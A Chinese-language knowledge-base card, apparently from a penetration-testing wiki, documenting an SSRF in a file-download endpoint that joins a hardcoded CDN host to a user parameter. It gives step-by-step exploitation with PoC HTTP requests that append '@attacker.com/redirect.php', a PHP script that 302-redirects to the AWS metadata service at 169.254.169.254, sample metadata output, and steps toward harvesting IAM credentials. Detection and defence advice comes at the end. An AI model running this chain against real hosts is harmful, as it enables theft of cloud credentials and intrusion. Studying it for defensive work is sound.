---
id: web-generic-ssrf-hardcoded-host-download-at-userinfo-metadata
title: 硬编码 CDN 主机的文件下载接口 SSRF：file 参数追加 @域名 改写取数主机，HTTPS 302 跳转读 AWS 元数据
type: scenario
domain: web
path: web/generic/ssrf
technique: hardcoded-host-download-at-userinfo-ssrf-metadata
tags:
- web
- ssrf
- download
- hardcoded-host
- userinfo
- url-parsing
- aws
- metadata
- cloud
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1264
  verified_at: '2026-12-14T18:24:11+08:00'
  notes: 已对照原文与截图核对：file=C:/Program Files/Git/2019/08/file.pdf@www.google.com 返回 Google 页面、@attacker.com/redirect.php 经 HTTPS 302 跳到 169.254.169.254 返回元数据目录（ami-id、identity-credentials/ 等）均与图 02/03 一致；原文未给应用版本，已 clear；仅演示到元数据目录列举未取凭据，confidence medium 合理
url: /docs/web/generic/ssrf/web-generic-ssrf-hardcoded-host-download-at-userinfo-metadata/
draft: false
kb_aliases:
- 硬编码主机下载 SSRF
- file 参数 @ 绕过
- 下载接口 SSRF
- AWS 元数据泄露
- 169.254.169.254 下载
- CDN 主机拼接 SSRF
---

## 一句话结论

当文件下载功能用「硬编码主机 + 用户 file 参数」拼接下载 URL 时，在 file 值末尾追加 `@<攻击者域名>` 可让下游 HTTP 客户端把 `@` 后的域名当作实际请求主机（userinfo/host 解析混淆），使下载请求被重定向到任意外部地址；再让该外部地址以 HTTPS 返回 302 跳到 `http://169.254.169.254/latest/meta-data/`，即可绕过协议限制读取 AWS 实例元数据（主机名、内外网 IP、实例信息等，幸运时还能取到凭据/公钥）。

## 原理

- **拼接式下载 URL**：功能通常形如
  ```php
  $host = 'https://cdn.redacted.com';
  $file = $_GET['file'];
  $download_url = $host . '/' . $file;
  ```
  正常访问 `?file=/2019/08/file.pdf` 时由 CDN 返回文件；文件名本身被编码，看似只能在下级路径里挑文件。
- **`@` 改写请求主机**：在 file 值末尾追加 `@www.google.com` 后，服务端拼接出的 URL 交给下游 HTTP 客户端时，`@` 后段被当作 authority/host 解析（URL 的 userinfo@host 语义被错误套用），实际请求落到 `www.google.com`，响应体就是目标站点内容——证明 file 参数可以控制取数主机，任意文件下载由此升级为 SSRF。
- **HTTPS 协议限制**：直接把 `http://169.254.169.254/latest/meta-data/` 放进 file 的 `@` 后段没有响应，因为下载器基于硬编码的 `https://` URL/协议校验，不会请求 HTTP 目标。需要先落到一个 **HTTPS 域名**，再由它 302 跳到 HTTP 元数据地址（后端跟随跳转时不复查协议）。
- **跳板实现**：攻击者在自己可控的 HTTPS 站点放一个 `redirect.php`：
  ```php
  <?php header('location: http://169.254.169.254/latest/meta-data/');
  ```
  请求 `?file=/2019/08/file.pdf@attacker.com/redirect.php`，后端请求 `https://attacker.com/redirect.php`，收到 302 后跟随到 link-local 元数据服务并回显。
- **为什么成立**：下载器对“硬编码主机”的信任只停留在字符串拼接层，没有在拼接后用 `parse_url` 校验最终 host，也没有禁止 302 跳转到私网/链路本地地址；URL 解析差异 + 跳转跟随共同绕过主机与协议限制。

## 触发条件

- 存在服务端下载/抓取接口，URL 由「固定主机 + 用户可控路径」拼接而成，且响应内容会回显/落盘。
- 下游 HTTP 客户端对 `@` 的解析使 `@` 后段成为实际主机（原文演示成功；不同客户端行为可能不同）。
- 后端允许跟随 HTTP 302 跳转，且跳转目标不做私网/链路本地校验。
- 目标运行在 AWS（或其他提供 169.254.169.254 元数据的云）上，攻击者能访问一个 HTTPS 跳板域名。
- 元数据服务未强制 IMDSv2（或可绕过）。

## 利用步骤

1. 找到下载链接（如 `GET /download?file=/2019/08/file.pdf`），确认 file 参数拼在固定主机之后。
2. 在 file 值末尾追加 `@www.google.com`，观察响应是否变成 Google 等外部站点内容，确认主机可被改写。
3. 直接尝试 `@169.254.169.254/latest/meta-data/`：若因 HTTPS/协议限制无响应，改用 HTTPS 跳板。
4. 在自己可控的 HTTPS 域名放置 302 跳转到 `http://169.254.169.254/latest/meta-data/` 的脚本，file 改为 `...@attacker.com/redirect.php`。
5. 读取回显的元数据目录；继续请求 `hostname/`、`local-ipv4`、`public-ipv4`、`iam/security-credentials/<role>`、`public-keys/`、`identity-credentials/` 等子路径，评估能否拿到临时凭证或 SSH 公钥/私钥。
6. 若拿到凭据，用其访问对应云 API/实例，评估权限范围。

## PoC

```http
GET /download?file=/2019/08/file.pdf@www.google.com HTTP/1.1
Host: redacted.com

# 响应体为 www.google.com 的 HTML，证明取数主机被 @ 后段改写
```

```http
GET /download?file=/2019/08/file.pdf@attacker.com/redirect.php HTTP/1.1
Host: redacted.com
```

```php
<?php
// attacker.com/redirect.php：HTTPS 跳板 -> HTTP 元数据
header('location: http://169.254.169.254/latest/meta-data/');
```

```text
# 响应（节选）为 AWS 元数据目录：
ami-id
ami-launch-index
ami-manifest-path
block-device-mapping/
events/
hostname
identity-credentials/
instance-action
instance-id
instance-type
local-hostname
local-ipv4
mac
metrics/
network/
placement/
profile
public-hostname
public-ipv4
public-keys/
reservation-id
security-groups
services/
```

说明：原文在真实项目中用上述两跳（@ 改写主机 + HTTPS 302 到元数据）成功把 `169.254.169.254/latest/meta-data/` 目录列进下载响应（Burp 截图）；`@` 改写主机的具体客户端解析细节原文未展开，故 confidence 定为 medium，复用时需按目标客户端验证 `@` 行为。

## 变体与关联

- 变体：`@` 可能出现在 file 值中间/开头；也可用 `#`、`?`、反斜杠、双重编码等解析差异改写 host，取决于下游客户端。
- 变体：若后端允许 `http://` 目标则无需 HTTPS 跳板；若禁止跟随跳转，可尝试用 DNS 指向 169.254.169.254 的域名或重绑定。
- 关联：[[web-generic-ssrf-php-parse-url-libcurl-multi-at-differential]]（parse_url 与 libcurl 对多 @ 的解析差异，同为 userinfo/host 混淆）；[[web-generic-ssrf-cracking-the-lens-uribuilder-raw-uri-userinfo-bypass]]（@ 请求行改写 authority）；[[web-generic-ssrf-cloud-metadata]]（元数据 SSRF 通用卡）；[[web-generic-ssrf-resumable-range-download-302-follow-stored-file-echo]]（下载器跟随 302 把内网响应持久化回显）。
- 边界：下游客户端不把 @ 后段当作 host、后端拼接后做 host 校验、禁止跟随跨协议跳转、元数据强制 IMDSv2 且无 token 时，该链不成立。

## 检测与防御

- 检测：file 类下载参数出现 `@`、`#`、`://`、编码后的 `%40`；下载响应内容为外部站点 HTML 或云元数据目录；下载请求的源 IP 对 169.254.169.254/内网地址发起请求。
- 防御：拼接 URL 后用 `parse_url` 校验最终 scheme/host 必须属于预期 CDN 域名，拒绝 userinfo；下载器禁止跟随跳转或对跳转目标再次做私网/链路本地校验；出网侧封禁 169.254.169.254 与内网网段；启用 IMDSv2 并限制元数据权限。
- 加固：下载接口只接受相对路径并在服务端映射到固定目录/对象键；对下载参数做白名单（不允许 `@`、协议、斜杠穿越）；云上实例使用最小权限角色，避免元数据泄露即失守。
